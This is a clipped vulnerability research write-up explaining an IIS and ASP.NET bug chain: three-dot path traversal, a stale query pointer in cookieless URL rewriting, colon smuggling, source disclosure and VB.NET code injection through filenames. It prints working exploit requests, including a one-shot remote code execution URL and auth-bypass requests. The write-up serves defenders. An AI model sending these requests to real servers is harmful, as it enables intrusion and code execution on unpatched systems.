---
title: "NemesIIS: The Path to RCE in Microsoft IIS"
source: https://www.slcyber.io/research/nemesiis-writeup
source_host: www.slcyber.io
clip_date: 2026-12-11T11:05:18+08:00
trace_id: 97e61659-206e-4319-bdeb-919bf5762539
content_hash: 89444ea6d04f7b15c909e295975dcf076663f7baa9575b0345cad6b8a8d705b8
status: synced
tags: []
series: null
feed_source: Searchlight Cyber·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 29
  succeeded: 29
  failed_urls: []
notion_page_id: 43375244-d011-815d-b05b-e61d9a861bf2
ioc:
  cves:
    - CVE-2023-36899
    - CVE-2026-142748
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

This website uses cookies

We use cookies to enhance your experience and analyze our website traffic. Manage your preferences or simply accept to continue.

Details

-   [x] 
    
    Necessary cookies help make a website usable by enabling basic functions like page navigation and access to secure areas of the website. The website cannot function properly without these cookies.
    
    -   [Cloudflare](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.cloudflare.com/privacypolicy/ "Learn more about this provider Cloudflare's privacy policy - opens in a new window") 
        
        **cf.turnstile.u** This cookie is used to distinguish between humans and bots.
        
    -   [Cookiebot](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.cookiebot.com/goto/privacy-policy/ "Learn more about this provider Cookiebot's privacy policy - opens in a new window") 
        
        **CookieConsent** Stores the user's cookie consent state for the current domain
        
    -   [Eyeota](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.eyeota.com/privacy-center "Learn more about this provider Eyeota's privacy policy - opens in a new window") 
        
        **SERVERID** This cookie is used to assign the visitor to a specific server - this function is necessary for the functionality of the website.
        
    -   [Google](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://business.safety.google/privacy/ "Learn more about this provider Google's privacy policy - opens in a new window") 
        
        Some of the data collected by this provider is for the purposes of personalization and measuring advertising effectiveness. The provider may use the IP Addresses for ads measurement and ads personalization.
        
        **test_cookie** Used to check if the user's browser supports cookies.
        
        **\_GRECAPTCHA** This cookie is used to distinguish between humans and bots. This is beneficial for the website, in order to make valid reports on the use of their website.
        
    -   [HubSpot](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://legal.hubspot.com/privacy-policy?__hstc=267137489.b6b48c8e6daf914c9424f02c59e89bd6.1796958325099.1796958325099.1796958325099.1&__hssc=267137489.1.1796958325099&__hsfp=b1d57fd9d222492a79699ce5cb151326 "Learn more about this provider HubSpot's privacy policy - opens in a new window") 
        
        **rc::a** This cookie is used to distinguish between humans and bots. This is beneficial for the website, in order to make valid reports on the use of their website.
        
        **rc::b** This cookie is used to distinguish between humans and bots.
        
        **rc::c** This cookie is used to distinguish between humans and bots.
        
        **rc::f** This cookie is used to distinguish between humans and bots.
        
        **cookietest** This cookie is used to determine if the visitor has accepted the cookie consent box.
        
    -   [LinkedIn](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.linkedin.com/legal/privacy-policy "Learn more about this provider LinkedIn's privacy policy - opens in a new window") 
        
        **bcookie** Used in order to detect spam and improve the website's security.
        
        **li_gc** Stores the user's cookie consent state for the current domain
        
    -   [
        
        bamboohr.com  
        slcyber.io  
        www.slcyber.io
        
        ](#)
        
        **\_cfuvid \[x3\]** This cookie is a part of the services provided by Cloudflare - Including load-balancing, deliverance of website content and serving DNS connection for website operators.
        
    -   [
        
        captivate.fm  
        vimeo.com
        
        ](#)
        
        **cf_clearance \[x2\]** This cookie is used to distinguish between humans and bots.
        
    -   [
        
        hsadspixel.net  
        hs-banner.com  
        hs-sites-eu1.com  
        hubspotusercontent-eu1.net  
        linkedin.com  
        vimeo.com  
        x.com
        
        ](#)
        
        **\__cf_bm \[x16\]** This cookie is used to distinguish between humans and bots. This is beneficial for the website, in order to make valid reports on the use of their website.
        
    
-   Preference cookies enable a website to remember information that changes the way the website behaves or looks, like your preferred language or the region that you are in.
    
    -   [LinkedIn](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.linkedin.com/legal/privacy-policy "Learn more about this provider LinkedIn's privacy policy - opens in a new window") 
        
        **lidc** Registers which server-cluster is serving the visitor. This is used in context with load balancing, in order to optimize user experience.
        
    -   [www.slcyber.io](#)
        
        **adroll#adroll** Stores the user's cookie consent state for the current domain
        
    
-   Statistic cookies help website owners to understand how visitors interact with websites by collecting and reporting information anonymously.
    
    -   [HubSpot](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://legal.hubspot.com/privacy-policy?__hstc=267137489.b6b48c8e6daf914c9424f02c59e89bd6.1796958325099.1796958325099.1796958325099.1&__hssc=267137489.1.1796958325099&__hsfp=b1d57fd9d222492a79699ce5cb151326 "Learn more about this provider HubSpot's privacy policy - opens in a new window") 
        
        **\__hssc** Identifies if the cookie data needs to be updated in the visitor's browser.
        
        **\__hssrc** Used to recognise the visitor's browser upon reentry on the website.
        
        **\__hstc** Sets a unique ID for the session. This allows the website to obtain data on visitor behaviour for statistical purposes.
        
        **hubspotutk** Sets a unique ID for the session. This allows the website to obtain data on visitor behaviour for statistical purposes.
        
        **hs-cta-interactions#cta** Collects statistics on the visitor's visits to the website, such as the number of visits, average time spent on the website and what pages have been read.
        
    -   [Microsoft](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://privacy.microsoft.com/en-us/privacystatement "Learn more about this provider Microsoft's privacy policy - opens in a new window") 
        
        **c.gif** Collects data on the user’s navigation and behavior on the website. This is used to compile statistical reports and heatmaps for the website owner.
        
        **\_cltk** Registers statistical data on users' behaviour on the website. Used for internal analytics by the website operator.
        
        **\_clck** Collects data on the user’s navigation and behavior on the website. This is used to compile statistical reports and heatmaps for the website owner.
        
        **\_clsk \[x2\]** Registers statistical data on users' behaviour on the website. Used for internal analytics by the website operator.
        
    -   [PubMatic](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://pubmatic.com/legal/privacy/ "Learn more about this provider PubMatic's privacy policy - opens in a new window") 
        
        **PugT** Used to determine the number of times the cookies have been updated in the visitor's browser. Used to optimize the website's server efficiency.
        
    -   [player.captivate.fm](#)
        
        **listenerId** Implements audio-files on the website, and determines how many and who have listened to these files.
        
    
-   Unclassified cookies are cookies that we are in the process of classifying, together with the providers of individual cookies.
    
    -   [TechTarget](#) [Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://www.techtarget.com/privacy-policy-may25/?utm_source=cmp&utm_medium=banner&utm_campaign=consent&utm_term=privacy "Learn more about this provider TechTarget's privacy policy - opens in a new window") 
        
        **a/gif.gif** Pending
        
    -   [Twitter Inc.](#)[Learn more about this provider ![opens in a new window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8181a739bd0ed0fd.png)](https://twitter.com/en/privacy "Learn more about this provider Twitter Inc.'s privacy policy - opens in a new window") 
        
        **i/jot/embeds** Pending
        
    -   [cdn.jsdelivr.net](#)
        
        **6a2184b69833d9fd0aa95783#pages** Pending
        
    

\[#IABV2_TITLE#\]

\[#IABV2_BODY_INTRO#\]

\[#IABV2_BODY_LEGITIMATE_INTEREST_INTRO#\]

\[#IABV2_BODY_PREFERENCE_INTRO#\]

\[#IABV2_BODY_PURPOSES_INTRO#\]

\[#IABV2_BODY_PURPOSES#\]

\[#IABV2_BODY_FEATURES_INTRO#\]

\[#IABV2_BODY_FEATURES#\]

\[#IABV2_BODY_PARTNERS_INTRO#\]

\[#IABV2_BODY_PARTNERS#\]

About

Cookies are small text files that can be used by websites to make a user's experience more efficient.  
  
The law states that we can store cookies on your device if they are strictly necessary for the operation of this site. For all other types of cookies we need your permission.  
  
This site uses different types of cookies. Some cookies are placed by third party services that appear on our pages.  
  
You can at any time change or withdraw your consent from the Cookie Declaration on our website.  
  
Learn more about who we are, how you can contact us and how we process personal data in our Privacy Policy.  
  
Please state your consent ID and date when you contact us regarding your consent.

### Table of Contents

> The technical details of this research article was held back due to give defenders time to implement necessary mitigations. A research article was released with a PoC from Vuln Check. As of 23:24:59 UTC, in the wild exploitation was recorded by GreyNoise. As a result, our team has published the full technical write up to assist defenders in understanding the complete technical details of our finding.

### Backstory

If you're in infosec, you have seen all the `2shell` vulnerabilities all over the news. This includes memory corruption in both Apache and Nginx. While a lot of research and effort has been put into these targets, perhaps because it's not fully open source, the IIS + ASP.NET pipeline has not received as much attention. However, my security research 'gut feel' told me that IIS was potentially a very good target, since it's less looked at and has a much larger by-default surface than other web servers, including some truly bizarre behavior - shortnames and `::$INDEX_ALLOCATION`, anyone?

Back in August, I spent a significant amount of time looking at IIS using a combination of manual analysis and GPT 5.6-Sol. The reverse engineering, which historically has been very time-consuming and painful, is now almost trivial. At the time, I didn't find anything crazy worth reporting, but I kept the decompilation on disk.

Two months later, the frontier has moved significantly. I was invited to privately test the new Daybreak Blue 6 Astra. I immediately felt IIS was worth revisiting with this new model due to the complexity and sheer size of IIS, which I felt Astra was able to handle. With a lot of handholding and direction, Astra and I found some pretty crazy stuff! My journey is detailed below, and I hope you enjoy the ride.

### TL;DR

On a stock Windows machine with IIS + ASP.NET Framework installed, the following request results in a one-shot RCE:

```yaml
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-Marker%E2%80%9D)=%E2%80%9Chackedhacked%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Host: 10.37.129.3
Connection: close

...

HTTP/1.1 200 OK
Cache-Control: private
Server: Microsoft-IIS/10.0
X-Marker: hackedhacked
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Thu, 26 Nov 2026 08:46:00 GMT
Connection: close
Content-Length: 0
```

It looks a bit insane, huh? Read on to understand why this works.

### The Beginning

To make sure we are on the same page, let's understand how IIS routes requests and how ASP.NET receives them. If you are not familiar with the different families of ASP, there are three language runtimes and frameworks with confusingly similar names out there:

\- Classic ASP  
\- ASP.NET, which runs on the.NET Framework  
\- ASP.NET Core, which runs on.NET Core

Classic ASP is an ancient technology from the early days. You would write `.asp` files interspersing HTML and executable code in `<% ... %>` tags. Classic ASP is now mostly dead and rarely runs in production, and we don't discuss it here.

ASP.NET is a web framework built on top of the.NET Framework. The.NET Framework itself is both a language runtime which compiles both C# and VB.NET and a collection of base classes for things like Strings and IO. Although the.NET Framework is now feature-frozen, most big applications running on the IIS stack still run on ASP.NET, such as Microsoft Exchange, SharePoint, Sitecore and others. This is the framework we will target in this blog post.

ASP.NET Core runs on.NET, which is a runtime and library for C#, F# and VB.NET rewritten from the ground up to be platform-agnostic. Whilst ASP.NET applications can only be deployed on IIS without huge workarounds,.NET Core can be deployed in many ways, including the newer lightweight web server Kestrel. The bugs we discuss today only impact ASP.NET and not ASP.NET Core.

We also need to understand a bit about how the stack parses requests. All HTTP requests first come to HTTP.sys, which is a kernel-level module used to parse the request into structured data. Once the request has been parsed, it gets sent to IIS. Since IIS 7, IIS and ASP.NET run in a shared process where they ferry data back and forth multiple times. Rather than being a clean separation of IIS handing off request data to ASP.NET, ASP.NET will often call back into IIS to do things like path parsing.

The bugs we discuss today will involve both native IIS code and ASP.NET code itself.

### Gadget A: Path Traversal in ASP.NET

Both IIS and ASP.NET keep many views of the same URL on the request object at the same time. For a simple sample request:

```
GET /app/page.aspx/extra?x=1
```

IIS passes ASP.NET the following values:

```
Request.FilePath     - "/app/page.aspx"
Request.Path         - "/app/page.aspx/extra"
Request.PhysicalPath - "C:\inetpub\wwwroot\app\page.aspx"
```

It is important that these values agree, as both IIS and ASP.NET often need to make independent routing and authorization decisions based on the same URL. For example, a user might want to block access to `/admin` at the IIS level:

```xml
<configuration>
  <location path="admin">
    <system.web>
      <authorization>
        <deny users="*" />
      </authorization>
    </system.web>
  </location>
</configuration>
```

Under this configuration, a request to `/admin/Default.aspx` would be denied. If IIS sees that the FilePath starts with `/foo`, but ASP.NET somehow is made to believe it starts with `/admin`, this could result in an authorization bypass. Creating this confusion has been the subject of many, many IIS bugs in the past.

### Legacy Path Handling

Historically, Windows had lots of issues handling long paths over 260 characters, or paths containing certain banned characters such as `<` (which had been historically used as a wildcard). While modern Windows today has a much more robust system for handling these paths, the scar tissue of these historical issues is present in.NET Framework in the configuration option `Switch.System.IO.UseLegacyPathHandling`. For all its path handling,.NET Framework has two different branches, one using older APIs and one using newer APIs, and exposes this switch as a form of backwards compatibility. For a default web.config, `Switch.System.IO.UseLegacyPathHandling` is true, and the legacy path handling will be used for maximum backwards compatibility. The decision is made based on the HTTP runtime version targeted by this application:

```
// mscorlib  AppContextDefaultValues
if (version <= 40601) {
    AppContext.DefineSwitchDefault("Switch.System.IO.UseLegacyPathHandling", true);
    ...
}
```

If the configuration targets a framework version less than `4.6.2`, the legacy handling will be used. Note that this is not the same thing as the actual version of.NET Framework running! It is common to run the latest.NET Framework in production but target an older version for compatibility reasons. It's very common to see something like this:

```xml
<system.web>
    <compilation debug="true" targetFramework="4.8"/>
    <httpRuntime targetFramework="4.5"/>
</system.web>
```

This application uses the latest version 4.8.x to compile the application, but it targets 4.5, so the legacy path handling is turned on. In our experience, a majority of applications either don't specify the `targetFramework` or keep it less than 4.6.2, leading to the vulnerable legacy path handling behavior we are about to discuss.

### Legacy Traversals

If you have ever looked at one of those blind LFI wordlists, you may have seen a path traversal like `/.../.../.../.../`. I had never seen this work anywhere, and thought that three-dot traversals like this were a dead bug class from some ancient era. HTTP.sys, IIS and ASP.NET all treat three dots as a regular filename. `System.IO.Path.LegacyNormalizePath`, however, does not:

```powershell
if (numDots >= 2) {
    if (path[start + 1] == '.') {
        for (int i = start + 2; i < start + numDots; i++)
            if (path[i] != '.')
                throw new ArgumentException("Arg_PathIllegal");
        numDots = 2;                    // "...", "....", "....." all become ".."
    }
    ...
}
if (numDots == 2) buffer.Append('.');
buffer.Append('.');
```

This means a path like `\aaa\bbb\...\ccc\.....\ddd` will reach `\aaa\ddd` on disk as the multi-dot segments are treated as traversals. So why hasn't every ASP.NET application using the legacy path handling been hacked yet? It turns out that ASP.NET considers this case and runs a check on every incoming request called `IsSuspiciousPhysicalPath(string path)`:

```kotlin
// System.Web.Util.FileUtil
static bool IsSuspiciousPhysicalPath(string path, out bool pathTooLong) {
    if (path.Length > 259 || path.IndexOf(':', 2) > 0 || /* snip */) {
        pathTooLong = true;                       // too long, or a stray colon
        return true;
    }
    pathTooLong = false;
    return string.Compare(path, Path.GetFullPath(path), OrdinalIgnoreCase) != 0;
}

static bool IsSuspiciousPhysicalPath(string path) {
    bool pathTooLong;
    if (!IsSuspiciousPhysicalPath(path, out pathTooLong)) return false;
    if (!pathTooLong) return true;

    // Fallback for "too long" paths
    int i = path.IndexOf("\\..", StringComparison.Ordinal);
    if (i >= 0 && (path.Length == i + 3 || path[i + 3] == '\\'))
        return true;

    for (int p = path.LastIndexOf('\\'); p >= 0; p = path.LastIndexOf('\\', p - 1)) {
        string prefix = path.Substring(0, p);
        if (!IsSuspiciousPhysicalPath(prefix, out pathTooLong))
            return false;
        if (!pathTooLong)
            return true;
    }
    return true;
}
```

The logic goes roughly as follows: if the path being checked is 'normal', meaning it is less than 260 characters and doesn't contain a colon,.NET compares the normalized and unnormalized versions of the path using `GetFullPath` and, if they don't match, marks them as suspicious and rejects them. This is safe - a path like `\a\...\b` will become `\b` under normalization and fail the check. However, if any of the 'long path' conditions are met, a hand-rolled path traversal detection function is used.

This hand-rolled detection doesn't check for `...` at all, but merely `\..\`. We have to be careful, as the function will recursively call itself. If at any point the path shrinks below 260 characters (since it recursively calls itself on its prefix), the behavior will revert back to the safe `GetFullPath` version. This is easy to handle - simply provide a valid path greater than 259 bytes with `\...\` segments after. This will pass all checks and allow a traversal!

### Exploitation

There are some immediate consequences.

This path traversal allows you to hit any `aspx` file on disk, even if it's not within the webroot:

```
GET /AAAA(240+ times)AAA/.../.../.../foo/bar.aspx HTTP/1.1
Host: iis-lab.example
Connection: close
```

If a user configures any sort of auth based on path, it can be bypassed. Consider a forms-authentication configuration which redirects all unauthenticated requests to /login:

```xml
<configuration>
  <system.web>
    <authentication mode="Forms">
      <forms loginUrl="~/Login.aspx" />
    </authentication>
    <authorization>
      <allow users="*" />
    </authorization>
  </system.web>

  <location path="admin">
    <system.web>
      <authorization>
        <deny users="?" />
      </authorization>
    </system.web>
  </location>
</configuration>
```

A request directly to `/admin` is blocked, but we can use the traversal here too:

```
GET /AAAA(250+ times)AAA/.../admin/Default.aspx HTTP/1.1
Host: iis-lab.example
Connection: close
```

As far as IIS is concerned, `...` is a directory or regular file, but to ASP.NET it is a traversal, leading to the bypass.

The main constraint here is that the `maxUrlLength` by default is 260 characters. The path checked by `IsSuspiciousPhysicalPath` is the concatenation of the webroot (e.g., `C:\inetpub\wwwroot`) and the path (e.g., `/foo/bar.aspx`). Since we need to pad out everything before the first `...` to 260 characters, and `C:\inetpub\wwwroot` itself is 18 characters, this only gives us 18 characters to do the traversal and the file, which is extremely limiting! If the application configures a `maxUrlLength` greater than 260 characters, the blast radius of this bug expands significantly. In a similar vein, if the webroot is a really long path such as `C:\foooooooooo\barrrrrrrrrrr\bazzzzzzzzzzz`, the concatenation of the root and path will reach 260 characters much sooner, leaving more breathing room for the traversal.

Note that this doesn't allow us to read arbitrary files on disk, as that is handled by IIS natively (which doesn't interpret the traversal).

Curious readers may wonder if we could try and hit the `path.IndexOf(':', 2) > 0` path instead. In a stock IIS + ASP.NET configuration, paths with `:` in them are rejected, meaning we can't hit this branch using this bug alone. But in the following sections, we will look at some weird behavior of IIS that will make this bug more impactful.

### Gadget B: Stale Pointer in Cookieless Rewrite Leads to Path/Query Confusion

If you have looked at IIS security in the past decade, cookieless sessions are a persistent theme and have been the source of many security issues. For those unaware, a cookieless session looks like this in a path:

```
GET /(S(X))/foo/bar.aspx HTTP/1.1
Host: iis-lab.example
Connection: close
```

The original idea of this feature was that the `(S(...))` construction could hold a session ID for browsers that don't support cookies, and that IIS would transparently rewrite the URL to remove the path-based cookie for downstream consumers. Of course, it's now 2026 and every browser supports cookies, so this feature from a legitimate standpoint is pretty much dead. However, cookieless token processing is enabled by default, making it a great attack surface. Highlights from the past include [authorization bypasses and privilege escalations](https://soroush.me/blog/cookieless-duodrop-iis-auth-bypass-app-pool-privesc-in-asp-net-framework-cve-2023-36899), as well as [disclosing source code](https://ptswarm.com/blog/source-code-disclosure-in-asp-net-apps/).

An ISAPI filter, `aspnet_filter.dll`, is installed and enabled whenever ASP.NET 4 is, and it strips these tokens before IIS routes the request. The application does not need to use cookieless sessions for this filter to be active.

The code to rewrite the path is native code, and handles resolving `.` and `..` as well as remembering the position of `?` indicating the query string. This is implemented as a giant state machine. Some reverse-engineered code is shown below:

```c
// iisutil.dll
if (part == ABS_PATH && *src == '?') {
    part       = QUERY_STRING;
    savedQuery = dst;                 // where the query starts in the output
}
...
if (action == ACTION_BACKUP) {        // resolve "/..": drop the previous segment
    dst--;
    while (dst - 1 > out && dst[-1] != '/')
        dst--;
    // savedQuery is not moved back with dst
}
...
*bytesCopied = (dst - out) * sizeof(WCHAR);
*queryOut    = savedQuery;
```

IIS needs to maintain a pointer to separate the path and the query. This is done via `savedQuery`, which records the index of the first `?` it sees. The problem arises when the query immediately follows a traversal (ACTION_BACKUP here), such as the following path:

```
/a/..?q=1
```

The sequence of events here is as follows:

\- By the time the `?` is reached, the `/a/` has been emitted and the two dots are pending.  
\- When encountering the `?`, `savedQuery` is set to `3`. This is because the output buffer only contains `/a/`, so the `dst` points to index 3.  
\- Due to the pending backup, `dst` is rewound until the output buffer just reads `/` and `dst` is 1; critically, this backup didn't update `savedQuery`, which is still at `3`.  
\- The loop proceeds to write the query text, so the output buffer is `/?q=1`.

This is the correct normalization of the path. However, `savedQuery` is stale at index 3! So IIS splits the query and path as follows:

```
Path : /?q
Query: =1
```

In this case, part of the query becomes part of the path!

### Yet Another Traversal

Let's consider what happens when we request the following:

```
GET /(X(A))/p/ssssss/..?\..\..?q=1 HTTP/1.1
Host: iis-lab.example
Connection: close
```

The cookieless session is removed and the path and query are passed for cleaning:

```
/p/ssssss/..?\..\..?q=1
```

Here, after going through the steps, the traversal sequence `\..\..` becomes part of the path due to the stale `savedQuery` bug:

```
Path :      /p/?\..\..
Query:      q=1
```

Did you see that? Our path now contains a traversal sequence! HTTP.sys would normally validate this, but when it sees the original request, it only thinks that `\..\..` is part of the query string, so it doesn't catch it.

My first thought finding this bug was that now we have an arbitrary path traversal, and we should be able to read files! But trying to read `win.ini` does not work; the reason is that IIS for its native file handling prefixes every path with `\\?\`, which disables interpretation of traversal sequences. However, ASP.NET does not do the same thing, so we can achieve some weird effects.

### Source Code Disclosure

Suppose you configure a handler to serve static files ending in `.js`:

```xml
<configuration>
  <system.webServer>
    <handlers>
      <add name="servejs" path="*.js" verb="GET" type="System.Web.StaticFileHandler"/>
    </handlers>
  </system.webServer>
</configuration>
```

Using the above bug, this is already enough to disclose the source code of any `aspx` file on disk. Let's see how with this request:

```
GET /(X(A))/Default.aspx.js/ssssss/..?\..\\\?q=1 HTTP/1.1
Host: iis-lab.example
Connection: close
```

After being rewritten due to the query bug, the information IIS has looks like this:

```
Path : /Default.aspx.js/?\..\\\
Query: q=1
```

IIS then has to separate this out to pass to ASP.NET. The `Path` is `/Default.aspx.js/?\..\\\` but the `FilePath` is `/Default.aspx.js`. IIS also has to construct the physical path on disk. IIS strips trailing slashes before doing this, so the physical path passed to ASP.NET is `C:\inetpub\wwwroot\Default.aspx.js\?\..`.

Since the physical path passed by IIS contains the path info, ASP.NET has logic to rewrite the physical path to remove it. The logic is as follows:

```
int pathInfoLength = path.Length - filePath.Length;

if (pathInfoLength > 0)
{
    pathInfo = path.Substring(filePath.Length);

    int remaining = pathTranslated.Length - pathInfoLength;
    if (remaining > 0)
        pathTranslated = pathTranslated.Substring(0, remaining);
}
```

Here, this code implicitly assumes that the length of the path info in the physical path is just the difference in lengths between the `Path` and the `FilePath`. This would normally be true, but in this case since the physical path had backslashes trimmed, it is no longer true. The code will calculate that the difference in lengths is 8 and subtract 8 characters from the end of the physical path, rewriting the physical path to `C:\inetpub\wwwroot\Default.aspx`.

So in this case, IIS has selected the `*.js` handler which is a static file handler, but the physical path now points to `C:\inetpub\wwwroot\Default.aspx`. This confusion results in a source code disclosure.

### Smuggling Banned Characters

Earlier, we mentioned that there were multiple conditions where ASP.NET fell back to the legacy vulnerable path handling. One of these was a path containing a colon `:` not as part of a drive letter. The check for this is quite straightforward in `HttpRequest.ValidateInputIfRequiredByConfig()`:

```
string path = this.Path;

if (path.IndexOfAny(invalidCharacters) >= 0)
    throw new HttpException(400, "Invalid request path");
```

The crucial detail here is that the `this.Path` used by this check is not the original URL, but instead the normalized path. This means that a path like `/:/../` will pass the check without throwing an exception. Consider a case where we have used our stale pointer bug and the path in the request pipeline is as follows:

```
/x:y/probe.ashx/?\..\..\..
```

IIS identifies the handler filename as: `/x:y/probe.ashx`, and `/?\..\..\..` is path info.

ASP.NET constructs Request.Path from the whole combined path. Its virtual-path normalization converts backslashes to forward slashes and resolves parent segments, leaving the path as `/x:y/probe.ashx/?/../../.. -> /`

Meanwhile, `FilePath` is constructed separately from the script-name portion. It has no appended parent segments to cancel its components:

```
Request.Path after normalization: /
Request.FilePath                : /x:y/probe.ashx
```

This allows us to smuggle a colon into `FilePath` that would normally be blocked.

Earlier, we mentioned another serious limitation of the triple-dot traversal - the max URL length being 260. However, this is calculated based on the normalized `Request.Path`, which is `/` in this case. Therefore, this trick can also be used to neatly sidestep any issues with the max URL length blocking our `...` traversals. Combining this gadget with the previous therefore allows us to request and execute any `aspx` file on disk, regardless of length limitations.

### Memory Disclosure?

Keen-eyed readers might have realized that with a suitable request we can read past the buffer:

```
GET /(X(A))/a/..? HTTP/1.1
Host: iis-lab.example
Connection: close
```

Here, the saved query pointer is past the end of the output buffer, so it's reading wild memory. While this looks promising in theory, there's nothing obvious that discloses the query parameters in a stock configuration, and it is very unstable and can lead to crashes. Therefore we don't investigate it here.

### Gadget C: Code Injection in the VB.NET compiler

If you've ever audited an ASP.NET application, you've probably come across the `Language` declaration at the header of an `aspx` file:

```xml
<%@ Page Language="C#" %>
<!DOCTYPE html>
<html>
<body>
    <p>Server time: <%= System.DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") %></p>
</body>
</html>
```

You might wonder if this declaration is really necessary. After all, aren't all `aspx` pages C#? The answer is no: by default, pages will be compiled using VB.NET, and VB.NET is bundled and installed by default when you install the.NET Framework! The following page works:

```html
<!DOCTYPE html>
<html>
<body>
    <%
        Dim currentTime As DateTime = DateTime.Now
    %>
    <p>Server time: <%= currentTime.ToString("yyyy-MM-dd HH:mm:ss") %></p>
</body>
</html>
```

You can, of course, explicitly select `Language="VB"`, and a quick GitHub analysis shows that roughly 9% of pages do so. By default, pages are compiled and cached on first load. Verbose errors and other debug functionality require things like file names and line numbers, which source generation loses. ASP.NET's solution is to append debug pragmas during source generation to preserve this information. The above example, after debug information has been added, looks like this:

```html
' ... snip ...

Private Sub __Render__control1(ByVal __w As System.Web.UI.HtmlTextWriter, ByVal parameterContainer As System.Web.UI.Control)
    __w.Write("<!DOCTYPE html>"&ChrW(10)&"<html>"&ChrW(10)&"<body>"&ChrW(10)&"    ")

    #ExternalSource("C:\inetpub\wwwroot\Default.aspx",4)

        Dim currentTime As DateTime = DateTime.Now

    #End ExternalSource

    __w.Write(""&ChrW(10)&"    <p>Server time: ")

    #ExternalSource("C:\inetpub\wwwroot\Default.aspx",7)
        __w.Write( currentTime.ToString("yyyy-MM-dd HH:mm:ss") )
    #End ExternalSource

    __w.Write("</p>"&ChrW(10)&"</body>"&ChrW(10)&"</html>"&ChrW(10))
End Sub

' ... snip ...
```

The filename is part of the final file, and it's inserted like so:

```cpp
// System  Microsoft.VisualBasic.VBCodeGenerator
protected override void GenerateLinePragmaStart(CodeLinePragma e) {
    Output.WriteLine("");
    Output.Write("#ExternalSource(\"");
    Output.Write(e.FileName);
    Output.Write("\",");
    Output.Write(e.LineNumber);
    Output.WriteLine(")");
}
```

Crucially, the `FileName` is pre-normalization, which could contain `...` segments. We already have Gadget A which allows us to alias the file using an overlong URL; `/Default.aspx` and `/BBBBB<repeated>BBBBB/.../Default.aspx` both point to the same file. However, using the latter, the long URL is suddenly reflected in the filename:

```
#ExternalSource("C:\inetpub\wwwroot\BBBBB<snip>BBBBB\...\Default.aspx",4)
```

You will notice that `GenerateLinePragmaStart` does no escaping before placing the `FileName` in the VB. ASP.NET's apparent saving grace is that it rejects filenames containing `"` as a legacy Windows restriction. Likewise, the file name cannot end with `\`, since that's a directory separator. So is the code safe? Perhaps in a sane language it might have been, but VB supports fullwidth Unicode characters like `＂` as well as curly quotes `“` and `”` in place of a normal double quote. Unlike the ASCII double quote, these are valid in filenames and escape the generated source, allowing us to inject code into the page compilation.

We have to be careful, since the filename may get injected into the generated source multiple times. For the above `aspx`, one can use this payload:

```
A”,1)
#End ExternalSource
Response.Write(“INJECTED-”)
Response.Write(43-1)
#ExternalSource(“BBBBBBBB
```

Here, we have to use U+2028 as a line break, as an ASCII newline is also invalid in a file. Stuffing it into the URL and padding it out to trigger the long URL behavior, we get:

```
GET /A%E2%80%9D,1)%E2%80%A8%23End%20ExternalSource%E2%80%A8Response.Write(%E2%80%9CINJECTED-%E2%80%9D)%E2%80%A8Response.Write(43-1)%E2%80%A8%23ExternalSource(%E2%80%9CBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB/.../Default.aspx HTTP/1.1
Host: 10.211.55.3
Accept-Encoding: identity
Cache-Control: no-cache
Connection: close
```

And the response:

```html
INJECTED-42<!DOCTYPE html>
<html>
<body>
    INJECTED-42
    <p>Server time: INJECTED-422026-11-27 15:06:52</p>
</body>
</html>
```

Success! We have demonstrated code execution against a harmless VB page. The consequences are quite severe - any IIS + ASP.NET setup that has any `aspx` file that's VB or doesn't declare a language results in a trivial single-request RCE.

### All Together Now

